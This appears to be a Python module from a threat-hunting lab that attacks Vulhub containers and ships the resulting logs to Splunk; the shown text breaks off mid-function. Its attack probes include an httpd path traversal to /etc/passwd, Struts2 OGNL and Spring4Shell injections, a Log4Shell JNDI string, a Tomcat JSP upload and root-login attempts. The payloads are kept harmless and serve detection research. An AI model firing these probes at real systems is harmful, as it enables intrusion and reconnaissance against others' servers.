"""Capture bounded Vulhub traffic and ship canonical, label-free Splunk events."""

from __future__ import annotations

import argparse
import json
import math
import os
import random
import re
import shlex
import socket
import struct
import sys
import time
from collections.abc import Iterable
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import httpx
import yaml

from scripts import lab_host, lab_targets
from scripts.hunt_bed import service_log_profiles
from scripts.hunt_bed.ingest_native import parse_time
from scripts.hunt_bed.service_log_profiles import Exec, Http, ServiceLogProfile, Stream

KEYS_DIR = Path("/Volumes/data01/hunt_keys")
ATTACKER_IP = "198.51.100.77"
BENIGN_IPS = tuple(f"192.0.2.{number}" for number in range(10, 31))
CANONICAL_SOURCETYPES = {
    "access_combined",
    "syslog",
    "container:stdout",
    "redis:log",
    "solr:log",
    "nginx:error",
    "tomcat:catalina",
} | service_log_profiles.sourcetypes()
_INDEX_RE = re.compile(r"^hb_lab_[A-Za-z0-9_-]{1,100}$")
_RAW_PATH_RE = re.compile(r"^[A-Za-z0-9._/-]+$")
# Salt master req channel (ZeroMQ); HTTP-preferred port picking lands on the salt-api port.
_PREFERRED_CONTAINER_PORTS = {"saltstack": 4506}
_COMBINED_RE = re.compile(r'^\S+ \S+ \S+ \[[^]]+\] "[A-Z]+ \S+ HTTP/\d(?:\.\d)?"')
_DOCKER_TS_RE = re.compile(r"^(\d{4}-\d{2}-\d{2}T\S+) (.*)$")
_NGINX_ERROR_RE = re.compile(
    r"\d{4}/\d{2}/\d{2} \d{2}:\d{2}:\d{2} \[(?:error|warn|notice|crit|alert|emerg)\]"
)
_TOMCAT_CATALINA_RE = re.compile(r"(?:org\.apache\.catalina|org\.apache\.coyote|INFO \[|SEVERE \[)")
_RAW_CVES = {
    "httpd/cve-2021-41773": "CVE-2021-41773",
    "struts2/s2-045": "CVE-2017-5638",
    "spring/cve-2022-22965": "CVE-2022-22965",
    "postgres/cve-2019-9193": "CVE-2019-9193",
    "elasticsearch/cve-2015-1427": "CVE-2015-1427",
}
_BENIGN_PATHS = (
    "/",
    "/favicon.ico",
    "/robots.txt",
    "/health",
    "/login",
    "/index.html",
    "/assets/app.css",
)
_USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/128.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "curl/8.5.0",
)


def _target_details(target_id: str) -> tuple[dict[str, Any] | None, str, str]:
    target = lab_targets._find_target(target_id)
    if target:
        if target.get("source") != "vulhub" or not target.get("path"):
            raise ValueError(f"target is not a Vulhub environment: {target_id}")
        path = str(target["path"])
    else:
        path = target_id.removeprefix("vulhub/")
        if (
            not _RAW_PATH_RE.fullmatch(path)
            or path.startswith("/")
            or any(part in ("", ".", "..") for part in path.split("/"))
        ):
            raise ValueError("raw Vulhub paths must be relative path components")
    return target, path, _target_kind(target_id, path)


def _target_kind(target_id: str, path: str) -> str:
    identity = f"{target_id}/{path}".lower()
    for marker, kind in (("redis", "redis"), ("solr", "solr"), ("log4j", "solr")):
        if marker in identity:
            return kind
    for marker, kind in (
        ("postgres", "postgres"),
        ("elasticsearch", "elasticsearch"),
        ("struts2", "struts2"),
        ("spring", "spring"),
        ("httpd", "httpd"),
        ("dns", "dns"),
        ("java", "java_rmi"),
        ("libssh", "libssh"),
        ("mysql", "mysql"),
        ("mongo-express", "mongo"),
        ("openssh", "openssh"),
        ("rsync", "rsync"),
        ("samba", "samba"),
        ("rocketmq", "rocketmq"),
        ("saltstack", "saltstack"),
        ("erlang", "erlang"),
        ("polkit", "polkit"),
        ("openssl", "openssl"),
        ("inetutils", "inetutils"),
        ("opensmtpd", "opensmtpd"),
        ("python", "python"),
        ("git", "git"),
        ("imagemagick", "imagemagick"),
        ("jmeter", "jmeter"),
        ("joomla", "joomla"),
        ("kibana", "kibana"),
        ("metersphere", "metersphere"),
        ("ofbiz", "ofbiz"),
        ("php", "php_fpm"),
        ("budibase", "budibase"),
        ("craftcms", "craftcms"),
        ("dataease", "dataease"),
        ("django", "django"),
        ("drupal", "drupal"),
        ("ingress-nginx", "ingress_nginx"),
        ("tikiwiki", "tikiwiki"),
        ("yapi", "yapi"),
    ):
        if marker in identity:
            return kind
    for marker in ("tomcat", "nginx"):
        if marker in identity:
            return marker
    return "generic"


# -- protocol helpers for non-HTTP services ----------------------------------


def _dns_query(host: str, port: int, qname: str = "example.com", qtype: str = "A") -> int:
    """Send a benign DNS A-query over UDP. Returns 1 on success."""
    query = _build_dns_query(qname, qtype)
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(query)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _build_dns_query(qname: str, qtype: str = "A") -> bytes:
    """Build a minimal DNS query packet."""
    import struct

    # Transaction ID + flags + counts
    header = struct.pack("!HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0)
    # Question section
    qname_bytes = b""
    for label in qname.split("."):
        qname_bytes += bytes([len(label)]) + label.encode("ascii")
    qname_bytes += b"\x00"
    qtype_val = 1 if qtype.upper() == "A" else 28  # A=1, AAAA=28
    question = qname_bytes + struct.pack("!HH", qtype_val, 1)  # type, class=IN
    return header + question


def _dns_axfr(host: str, port: int) -> int:
    """DNS zone transfer (AXFR) attack probe. TCP required."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # TCP DNS: length-prefixed query with AXFR (type=252)
            query = _build_dns_query("example.com", "AXFR")
            length = struct.pack("!H", len(query))
            conn.sendall(length + query)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _rmi_lookup(host: str, port: int, client_name: str = "portal-benign") -> int:
    """Benign RMI registry lookup (JRMP)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # JRMP: magic + type(LOOKUP=3) + stream version
            conn.sendall(b"\xac\xed\x00\x05\x00\x03" + client_name.encode() + b"\x00")
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _rmi_deserialize(host: str, port: int) -> int:
    """RMI deserialization attack probe."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # JRMP INVOKEDISTANT (type=2) with a minimal serialized object header
            conn.sendall(b"\xac\xed\x00\x05\x00\x02" + b"\x70\x76\x72\x00")
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _ssh_handshake(host: str, port: int) -> int:
    """Benign SSH protocol version exchange."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(b"SSH-2.0-PythonProbe\r\n")
            conn.recv(1024)
        return 1
    except OSError:
        return 0


def _ssh_auth_probe(host: str, port: int) -> int:
    """SSH auth probe (version exchange + disconnect)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(b"SSH-2.0-Attacker\r\n")
            conn.recv(1024)
            # Send SSH_MSG_DISCONNECT
            conn.sendall(b"\x03\x00\x00\x00\x0fSSH-2.0-Attacker\x03\x00\x00\x00\x00")
        return 1
    except OSError:
        return 0


def _mysql_handshake(host: str, port: int, user: str = "portal-benign") -> int:
    """Benign MySQL protocol handshake."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # Minimal MySQL handshake request
            body = (
                b"\x07\x00\x01\x03"
                + b"\x08\x00\x00\x00"
                + user.encode()
                + b"\x00\x6d\x79\x73\x71\x6c\x5f\x6e\x61\x74\x69\x76\x65\x5f\x70\x61\x73\x73\x77\x6f\x72\x64\x00\x00"
            )
            packet = struct.pack("!I", len(body)) + b"\x00" + body
            conn.sendall(packet)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _mysql_auth_bypass(host: str, port: int) -> int:
    """MySQL authentication bypass probe (empty password)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # Request with empty password
            body = b"\x07\x00\x01\x03" + b"\x08\x00\x00\x00" + b"root\x00" + b"\x00\x00"
            packet = struct.pack("!I", len(body)) + b"\x00" + body
            conn.sendall(packet)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _smtp_ehlo(host: str, port: int) -> int:
    """Benign SMTP EHLO."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(b"EHLO lab\r\n")
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _smtp_mail_probe(host: str, port: int) -> int:
    """SMTP mail probe (MAIL FROM)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(b"EHLO lab\r\nMAIL FROM:<attacker@lab>\r\n")
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _rsync_module_list(host: str, port: int) -> int:
    """Benign rsync module listing."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(b"\x00\x28\x00\x00\x00\x00\x00\x00module-list\x00\x00")
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _rsync_transfer(host: str, port: int) -> int:
    """Rsync file transfer probe."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(b"\x00\x28\x00\x00\x00\x00\x00\x00file-list\x00\x00")
            conn.recv(4096)
        return 1
    except OSError:
        return 0


_ZMTP_GREETING = b"\xff" + b"\x00" * 8 + b"\x7f" + b"\x03\x01" + b"\x00" * 52


def _salt_master_greeting(host: str, port: int) -> int:
    """ZMTP 3.0 greeting exchange with a salt master port (ZeroMQ)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(_ZMTP_GREETING)
            reply = conn.recv(64)
        if len(reply) >= 10 and reply[0] == 0xFF and reply[9] == 0x7F:
            return 1
    except OSError:
        return 0
    return 0


def _attack_saltstack(host: str, port: int) -> tuple[int, dict[str, object]]:
    greeting = _salt_master_greeting(host, port)
    if not greeting:
        return 0, {
            "protocol": "ZeroMQ 3.0 greeting handshake",
            "error": "no ZMTP greeting from the salt master port",
            "target": f"{host}:{port}",
        }
    return 1, {
        "protocol": "ZeroMQ 3.0 greeting handshake",
        "target": f"{host}:{port}",
        "note": "salt master req payload not replayed: salt payload framing not implemented",
    }


def _smb_negotiate(host: str, port: int) -> int:
    """SMB negotiation probe."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # SMB NEGOTIATE REQUEST (minimal)
            smb = b"\xffSMB" + b"\x72\x00\x00\x00" + b"\x00" * 23
            conn.sendall(smb)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _smb_enum(host: str, port: int) -> int:
    """SMB enumeration attack probe."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            smb = b"\xffSMB" + b"\x83\x00\x00\x00" + b"\x00" * 23
            conn.sendall(smb)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _rocketmq_heartbeat(host: str, port: int) -> int:
    """Benign RocketMQ heartbeat probe."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # RocketMQ heartbeat request (HEARTBEAT = 502)
            body = b"portal-benign"
            header = struct.pack("!I", len(body) + 4) + struct.pack("!H", 502)
            conn.sendall(header + body)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _rocketmq_broker_probe(host: str, port: int) -> int:
    """RocketMQ broker probe (broker heartbeat with elevated privileges)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            body = b"attacker"
            header = struct.pack("!I", len(body) + 4) + struct.pack("!H", 502)
            conn.sendall(header + body)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _erlang_greeting(host: str, port: int) -> int:
    """Benign Erlang distribution protocol greeting."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            # Erlang distribution NIF greeting
            cookie = b"erlang-cookie"
            name = b"benign@lab"
            packet = (
                b"\x00"
                + struct.pack("!B", len(name))
                + name
                + b"\x00"
                + struct.pack("!B", len(cookie))
                + cookie
            )
            conn.sendall(packet)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _erlang_nodetool_probe(host: str, port: int) -> int:
    """Erlang nodetool attack probe."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            cookie = b"erlang-cookie"
            name = b"attacker@lab"
            packet = (
                b"\x00"
                + struct.pack("!B", len(name))
                + name
                + b"\x00"
                + struct.pack("!B", len(cookie))
                + cookie
            )
            conn.sendall(packet)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _telnet_connect(host: str, port: int) -> int:
    """Benign telnet connection (inetutils)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def _telnet_login(host: str, port: int) -> int:
    """Telnet login probe (inetutils)."""
    try:
        with socket.create_connection((host, port), timeout=5.0) as conn:
            conn.settimeout(5.0)
            conn.sendall(b"root\r\n")
            conn.recv(4096)
        return 1
    except OSError:
        return 0


def canonical_sourcetype(target_id: str, raw_line: str) -> str:
    """Map a raw service log line to its canonical Splunk TA sourcetype."""
    _target, path, kind = _target_details(target_id)
    if kind == "redis":
        return "redis:log"
    if kind == "solr":
        return "solr:log"
    if kind in {"nginx", "tomcat", "httpd", "struts2", "spring"}:
        if _COMBINED_RE.match(raw_line):
            return "access_combined"
        if kind == "nginx" and _NGINX_ERROR_RE.match(raw_line):
            return "nginx:error"
        if kind == "tomcat" and _TOMCAT_CATALINA_RE.match(raw_line):
            return "tomcat:catalina"
    return "container:stdout"


def _dry_run_plan(target_id: str, index: str, benign_requests: int) -> dict[str, Any]:
    target, _path, kind = _target_details(target_id)
    host = str((target or {}).get("host", lab_targets.LAB_VULHUB_HOST))
    port = (target or {}).get("port")
    sourcetypes = (
        ["access_combined", "nginx:error"]
        if kind == "nginx"
        else (
            ["access_combined", "tomcat:catalina"]
            if kind == "tomcat"
            else ["access_combined", "syslog"]
            if kind == "httpd"
            else [{"redis": "redis:log", "solr": "solr:log"}.get(kind, "container:stdout")]
        )
    )
    plan = {
        "status": "dry_run",
        "target_id": target_id,
        "target_host": host,
        "port": port,
        "index": index,
        "benign_requests": benign_requests,
        "attack_requests": 3 if kind == "tomcat" else 1,
        "sourcetypes": sourcetypes,
        "key_path": str(KEYS_DIR / f"{index}_key.json"),
    }
    profile = service_log_profiles.PROFILES.get(kind)
    if profile:
        profile_section = {
            "profile": profile.kind,
            "images": list(profile.images),
            "sourcetypes": sorted(
                {stream.sourcetype for stream in profile.streams}
                | ({profile.log_sourcetype} if profile.log_sourcetype else set())
            ),
            "probes": {
                "benign": _probe_name(_benign_handler(kind), "http_get"),
                "attack": _probe_name(_attack_handler(kind), "web_attack_probe"),
            },
        }
        if profile.env_keys:
            profile_section["env_keys"] = list(profile.env_keys)
        plan["service_log_profile"] = profile_section
    else:
        gap = service_log_profiles.PROFILE_GAPS.get(kind)
        if gap:
            plan["service_log_gap"] = gap
    return plan


def _validate_request(index: str, benign_requests: int) -> None:
    if not _INDEX_RE.fullmatch(index):
        raise ValueError("index must start with hb_lab_ and contain only letters, digits, _ or -")
    if benign_requests < 0:
        raise ValueError("benign request count must be non-negative")


def _http_request(
    method: str, url: str, headers: dict[str, str], content: str | None = None
) -> int:
    response = httpx.request(
        method,
        url,
        headers=headers,
        content=content,
        timeout=8.0,
        follow_redirects=False,
        verify=False,
    )
    return int(response.status_code)


def _redis_command(host: str, port: int, *parts: str, client_name: str | None = None) -> None:
    with socket.create_connection((host, port), timeout=5.0) as connection:
        connection.settimeout(5.0)
        if client_name:
            connection.sendall(_resp("CLIENT", "SETNAME", client_name))
            if not connection.recv(1024):
                raise RuntimeError("Redis closed the client-name setup connection")
        connection.sendall(_resp(*parts))
        if not connection.recv(4096):
            raise RuntimeError("Redis returned no response to a read-only request")


def _resp(*parts: str) -> bytes:
    encoded = [part.encode("utf-8") for part in parts]
    return b"*%d\r\n" % len(encoded) + b"".join(
        b"$%d\r\n" % len(part) + part + b"\r\n" for part in encoded
    )


def _send_benign_traffic(
    kind: str, host: str, port: int, target_id: str, index: str, count: int
) -> int:
    rng = random.Random(f"{target_id}:{index}")
    for number in range(count):
        try:
            _benign_dispatch(kind, host, port, number)
        except OSError:
            continue
        if number + 1 < count:
            time.sleep(rng.uniform(0.04, 0.16))
    return count


# Lazy dispatch tables — populated after all handler functions are defined.
_BENIGN_DISPATCH: dict[str, tuple[str, ...]] = {}
_BENIGN_HANDLERS: dict[str, Any] = {}


def _benign_dispatch(kind: str, host: str, port: int, number: int) -> None:
    """Route a benign probe to the correct protocol handler."""
    handler = _benign_handler(kind)
    if handler:
        if kind == "redis":
            command = _BENIGN_DISPATCH.get("redis", ("PING",))[number % 4]
            handler(host, port, *command.split())
        elif kind == "dns":
            handler(host, port, "example.com", ("A", "AAAA", "MX", "TXT")[number % 4])
        elif kind == "java_rmi":
            handler(host, port, f"benign-{number}")
        elif kind == "mysql":
            handler(host, port, f"benign_{number}")
        else:
            handler(host, port)
    else:
        _http_request("GET", f"http://{host}:{port}/", _benign_headers())


def _benign_headers() -> dict[str, str]:
    return {
        "User-Agent": "Mozilla/5.0 Chrome/128.0",
        "X-Forwarded-For": BENIGN_IPS[0],
        "Accept": "text/html",
    }


def _postgres_startup(host: str, port: int, application_name: str) -> None:
    parameters = (
        b"user\x00portal_probe\x00database\x00postgres\x00application_name\x00"
        + application_name.encode("utf-8")
        + b"\x00\x00"
    )
    body = struct.pack("!I", 196608) + parameters
    message = struct.pack("!I", len(body) + 4) + body
    with socket.create_connection((host, port), timeout=5.0) as connection:
        connection.sendall(message)


def _send_web_attack_probe(kind: str, host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}
    base_url = f"http://{host}:{port}"
    if kind == "httpd":
        path = "/cgi-bin/.%2e/.%2e/.%2e/etc/passwd"
        _http_request("GET", f"{base_url}{path}", headers)
        return 1, {"headers": headers, "method": "GET", "path": path}
    if kind == "struts2":
        headers["Content-Type"] = "%{7*7}"
        _http_request("POST", f"{base_url}/", headers, "")
        return 1, {"headers": headers, "method": "POST", "path": "/", "body": ""}
    if kind == "spring":
        path = "/"
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        body = "class.module.classLoader.resources.context.parent.pipeline.first.pattern=probe"
        _http_request("POST", f"{base_url}{path}", headers, body)
        return 1, {"headers": headers, "method": "POST", "path": path, "body": body}
    if kind == "elasticsearch":
        path = "/_search"
        headers["Content-Type"] = "application/json"
        body = '{"script_fields":{"probe":{"script":"1+1"}}}'
        _http_request("POST", f"{base_url}{path}", headers, body)
        return 1, {"headers": headers, "method": "POST", "path": path, "body": body}
    raise ValueError(f"no web probe recipe for {kind}")


def _send_attack_probe(kind: str, host: str, port: int) -> tuple[int, dict[str, object]]:
    handler = _attack_handler(kind)
    return handler(host, port)  # type: ignore[no-any-return]


# Lazy dispatch tables — populated after all handler functions are defined.
_ATTACK_HANDLERS: dict[str, Any] = {}
_BENIGN_FALLBACKS: dict[str, Any] = {}
_ATTACK_FALLBACKS: dict[str, Any] = {}


def _benign_handler(kind: str) -> Any:
    """Protocol handler for a benign probe; None means the plain HTTP GET."""
    return _BENIGN_HANDLERS.get(kind) or _BENIGN_FALLBACKS.get(kind)


def _attack_handler(kind: str) -> Any:
    return _ATTACK_HANDLERS.get(kind) or _ATTACK_FALLBACKS.get(kind) or _attack_http_generic


def _probe_name(handler: Any, fallback: str) -> str:
    """Handler name for the dry-run plan; lambdas and the HTTP GET show the fallback."""
    name = getattr(handler, "__name__", "")
    return name.removeprefix("_") if name and name != "<lambda>" else fallback


def _attack_redis(host: str, port: int) -> tuple[int, dict[str, object]]:
    _redis_command(
        host,
        port,
        "EVAL",
        "return redis.call('PING')",
        "0",
        client_name=ATTACKER_IP,
    )
    return 1, {
        "client_name": ATTACKER_IP,
        "protocol": "RESP",
        "command": ["EVAL", "return redis.call('PING')", "0"],
    }


def _attack_nginx(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP}
    headers["Range"] = "bytes=0-0,1-1"
    _http_request("GET", f"http://{host}:{port}/", headers)
    return 1, {"headers": headers, "method": "GET", "path": "/"}


def _attack_solr(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"User-Agent": "${jndi:ldap://127.0.0.1:1/a}"}
    _http_request("GET", f"http://{host}:{port}/solr/", headers)
    return 1, {"headers": headers, "method": "GET", "path": "/solr/"}


def _attack_postgres(host: str, port: int) -> tuple[int, dict[str, object]]:
    _postgres_startup(host, port, ATTACKER_IP)
    return 1, {"protocol": "PostgreSQL startup", "application_name": ATTACKER_IP}


def _attack_tomcat(host: str, port: int) -> tuple[int, dict[str, object]]:
    jsp_url = f"http://{host}:{port}/probe.jsp"
    payload = '<%@ page contentType="text/plain" %>ok'
    count = 0
    probe_failed = False
    try:
        count += 1
        _http_request("PUT", jsp_url, {"X-Forwarded-For": ATTACKER_IP}, payload)
        count += 1
        _http_request("GET", jsp_url, {"X-Forwarded-For": ATTACKER_IP})
    except BaseException:
        probe_failed = True
        raise
    finally:
        try:
            count += 1
            status = _http_request("DELETE", jsp_url, {"X-Forwarded-For": ATTACKER_IP})
            if status not in {200, 202, 204, 404}:
                raise RuntimeError(f"Tomcat probe cleanup failed with HTTP {status}")
        except Exception:
            if not probe_failed:
                raise
    return count, {
        "method_sequence": ["PUT", "GET", "DELETE"],
        "path": "/probe.jsp",
        "body": payload,
    }


def _attack_dns(host: str, port: int) -> tuple[int, dict[str, object]]:
    _dns_axfr(host, port)
    return 1, {"protocol": "DNS AXFR", "target": f"{host}:{port}"}


def _attack_java_rmi(host: str, port: int) -> tuple[int, dict[str, object]]:
    _rmi_deserialize(host, port)
    return 1, {"protocol": "RMI deserialization", "target": f"{host}:{port}"}


def _attack_ssh(host: str, port: int) -> tuple[int, dict[str, object]]:
    _ssh_auth_probe(host, port)
    return 1, {"protocol": "SSH auth probe", "target": f"{host}:{port}"}


def _attack_mysql(host: str, port: int) -> tuple[int, dict[str, object]]:
    _mysql_auth_bypass(host, port)
    return 1, {"protocol": "MySQL auth bypass", "target": f"{host}:{port}"}


def _attack_smtp(host: str, port: int) -> tuple[int, dict[str, object]]:
    _smtp_mail_probe(host, port)
    return 1, {"protocol": "SMTP MAIL probe", "target": f"{host}:{port}"}


def _attack_rsync(host: str, port: int) -> tuple[int, dict[str, object]]:
    _rsync_transfer(host, port)
    return 1, {"protocol": "rsync file transfer", "target": f"{host}:{port}"}


def _attack_samba(host: str, port: int) -> tuple[int, dict[str, object]]:
    _smb_enum(host, port)
    return 1, {"protocol": "SMB enumeration", "target": f"{host}:{port}"}


def _attack_rocketmq(host: str, port: int) -> tuple[int, dict[str, object]]:
    _rocketmq_broker_probe(host, port)
    return 1, {"protocol": "RocketMQ broker probe", "target": f"{host}:{port}"}


def _attack_erlang(host: str, port: int) -> tuple[int, dict[str, object]]:
    _erlang_nodetool_probe(host, port)
    return 1, {"protocol": "Erlang nodetool", "target": f"{host}:{port}"}


def _attack_telnet(host: str, port: int) -> tuple[int, dict[str, object]]:
    _telnet_login(host, port)
    return 1, {"protocol": "telnet login", "target": f"{host}:{port}"}


def _attack_http_generic(host: str, port: int) -> tuple[int, dict[str, object]]:
    try:
        headers = {"X-Forwarded-For": ATTACKER_IP}
        _http_request("GET", f"http://{host}:{port}/", headers)
        return 1, {"headers": headers, "method": "GET", "path": "/"}
    except OSError:
        return 0, {"error": "HTTP probe failed", "target": f"{host}:{port}"}


def _attack_phase(
    kind: str, host: str, port: int, no_attack: bool
) -> tuple[str | None, str | None, int, dict[str, object]]:
    if no_attack:
        return None, None, 0, {}
    attack_start = _utc_timestamp()
    attack_count, attacker_indicators = _send_attack_probe(kind, host, port)
    return attack_start, _utc_timestamp(), attack_count, attacker_indicators


def _container_names(target_id: str, path: str) -> list[str]:
    compose_path = lab_targets._host_compose_path(path)
    result = lab_host._host_exec(
        f"docker compose -f {shlex.quote(compose_path)} ps --format json", timeout=20
    )
    if not result.get("ok"):
        raise RuntimeError(f"could not list containers for {target_id}: {result.get('output', '')}")
    rows = _parse_json_rows(result.get("output", ""))
    names = [str(row.get("Name") or row.get("Names") or row.get("ID") or "") for row in rows]
    names = sorted({name.strip().lstrip("/") for name in names if name.strip()})
    if not names:
        raise RuntimeError(f"no running containers found for {target_id}")
    return names


def _parse_json_rows(output: str) -> list[dict[str, Any]]:
    try:
        parsed: Any = json.loads(output)
    except json.JSONDecodeError:
        parsed = [json.loads(line) for line in output.splitlines() if line.lstrip().startswith("{")]
    if isinstance(parsed, dict):
        return [parsed]
    if isinstance(parsed, list):
        return [row for row in parsed if isinstance(row, dict)]
    return []


def _capture_container_logs(containers: list[str], since: str) -> list[tuple[str, str]]:
    captured = []
    for container in containers:
        command = f"docker logs --timestamps --since {shlex.quote(since)} {shlex.quote(container)}"
        result = lab_host._host_exec(command, timeout=60)
        if not result.get("ok"):
            raise RuntimeError(
                f"could not capture logs for {container}: {result.get('output', '')}"
            )
        captured.append((container, str(result.get("output", ""))))
    return captured


def _list_container_files(container: str, glob_pattern: str) -> list[str]:
    """List existing files matching a glob pattern inside a container via docker exec."""
    result = lab_host._host_exec(
        f'docker exec {shlex.quote(container)} sh -c \'for f in {glob_pattern}; do [ -f "$f" ] && echo "$f"; done\'',
        timeout=15,
    )
    if not result.get("ok"):
        return []
    return [f.strip() for f in str(result.get("output", "")).splitlines() if f.strip()]


def _capture_files_for_container(
    container: str,
    target_id: str,
    kind: str,
    keep_up: bool,
) -> list[tuple[str, str]]:
    """Capture log files for a single container based on its service kind."""
    results: list[tuple[str, str]] = []
    if kind == "tomcat":
        globs = (
            "/usr/local/tomcat/logs/localhost_access_log.*.txt",
            "/usr/local/tomcat/logs/catalina.*.log",
        )
        if not keep_up:
            matched = [(gp, _list_container_files(container, gp)) for gp in globs]
            if any(files for _gp, files in matched):
                stop = lab_host._host_exec(
                    f"docker stop -t 10 {shlex.quote(container)}",
                    timeout=30,
                )
                if stop.get("ok"):
                    for gp, files in matched:
                        for fpath in files:
                            cp = lab_host._host_exec(
                                f"docker cp {shlex.quote(container)}:{shlex.quote(fpath)} - | tar -xO",
                                timeout=30,
                            )
                            if cp.get("ok") and cp.get("output"):
                                results.append((gp.replace(".*", ""), str(cp.get("output", ""))))
                    return results
        for log_path in globs:
            results.extend(_capture_files_for_path(container, target_id, log_path, is_tomcat=True))
    elif kind == "solr":
        for log_path in (
            "/var/solr/logs/solr.log",
            "/opt/solr/server/logs/solr.log",
        ):
            results.extend(_capture_files_for_path(container, target_id, log_path, is_tomcat=False))
    return results


def _capture_files_for_path(
    container: str,
    target_id: str,
    log_path: str,
    *,
    is_tomcat: bool,
) -> list[tuple[str, str]]:
    """Capture a single log file path from a running container via docker exec."""
    result = lab_host._host_exec(
        f"docker exec {shlex.quote(container)} sh -c 'tail -q -n 1000 {log_path} 2>/dev/null'",
        timeout=30,
    )
    if result.get("ok") and result.get("output"):
        return [
            (
                log_path.replace(".*", "") if is_tomcat else log_path,
                str(result.get("output", "")),
            )
        ]
    return []


def _capture_container_files(
    containers: list[str],
    target_id: str,
    *,
    keep_up: bool = False,
) -> list[tuple[str, str]]:
    """Read native in-container log files (non-stdout) for known services.

    When keep_up is False (teardown path), stop the container first so that
    buffered log writers (e.g. Tomcat AccessLogValve) flush cleanly to disk,
    then extract files with docker cp (which works on stopped containers).
    When keep_up is True, fall back to docker exec on the running container.
    """
    _target, path, kind = _target_details(target_id)
    file_logs: list[tuple[str, str]] = []
    for container in containers:
        file_logs.extend(_capture_files_for_container(container, target_id, kind, keep_up))
    return file_logs


def _safe_timestamp(text: str, year: int) -> float | None:
    try:
        ts = parse_time(text, year)
    except (OverflowError, ValueError):
        return None
    if ts is None or not math.isfinite(ts) or ts < 0 or ts > time.time() + 86400:
        return None
    return ts


def _container_images(containers: list[str]) -> dict[str, str]:
    """Container name -> image repository name (last path component, no tag or digest)."""
    names = " ".join(shlex.quote(container) for container in containers)
    result = lab_host._host_exec(f"docker inspect -f '{{{{.Config.Image}}}}' {names}", timeout=30)
    if not result.get("ok"):
        raise RuntimeError(f"could not read container images: {result.get('output', '')[:300]}")
    images = str(result.get("output", "")).split()
    if len(images) != len(containers):
        raise RuntimeError("docker inspect did not return one image per container")
    repositories = (image.split("@", 1)[0].rsplit(":", 1)[0].rsplit("/", 1)[-1] for image in images)
    return dict(zip(containers, repositories, strict=True))


def _run_profile_exec(container: str, step: Exec) -> None:
    detach = " -d" if step.detach else ""
    argv = " ".join(shlex.quote(part) for part in step.argv)
    result = lab_host._host_exec(f"docker exec{detach} {shlex.quote(container)} {argv}", timeout=60)
    if not result.get("ok"):
        raise RuntimeError(
            f"service log step failed on {container}: {str(result.get('output', ''))[:400]}"
        )


def _run_profile_http(step: Http, host: str, port: int) -> None:
    try:
        response = httpx.request(
            step.method,
            f"http://{host}:{port}{step.path}",
            content=step.body,
            headers={"Content-Type": "application/json"},
            timeout=15.0,
            verify=False,
        )
    except httpx.HTTPError as exc:
        raise RuntimeError(
            f"service log step {step.method} {step.path} did not reach {host}:{port}: {exc}"
        ) from exc
    if response.status_code >= 400:
        raise RuntimeError(
            f"service log step {step.method} {step.path} failed with HTTP {response.status_code}: "
            f"{response.text[:300]}"
        )


def _stream_time(line: str, stream: Stream, year: int) -> float | None:
